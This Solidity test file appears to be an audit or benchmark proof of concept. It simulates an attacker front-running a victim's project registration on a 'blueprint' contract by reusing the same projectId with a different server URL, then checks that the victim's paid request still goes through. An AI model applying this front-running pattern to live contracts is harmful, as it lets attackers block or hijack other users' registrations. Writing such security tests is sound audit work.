// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_205_L09_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xB0B);
        address attacker = address(0xA11CE);
        bytes32 pid = keccak256("frontrun-project");
        string memory proposal = "proposal";
        string memory attackerURL = "https://attacker.example";
        string memory victimURL = "https://victim.example";

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        _setupPayment(victim);

        // Attacker front-runs with the same projectId and proposal but a different serverURL.
        vm.prank(attacker);
        blueprint.createProjectIDAndDeploymentRequest(pid, proposal, attackerURL);

        // Victim's legitimate request should still succeed and pay the fee.
        uint256 beforeBal = mockToken.balanceOf(victim);
        bytes memory data = abi.encodeWithSignature(
            "createAgentWithToken(bytes32,string,address,string,address)",
            pid,
            proposal,
            address(0),
            victimURL,
            address(mockToken)
        );
        vm.prank(victim);
        (bool ok,) = address(blueprint).call(data);
        assertTrue(ok, "victim request blocked by front-run");
        assertEq(mockToken.balanceOf(victim), beforeBal - 100e18, "victim fee not paid");
    }

    function _setupPayment(address victim) private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }
}
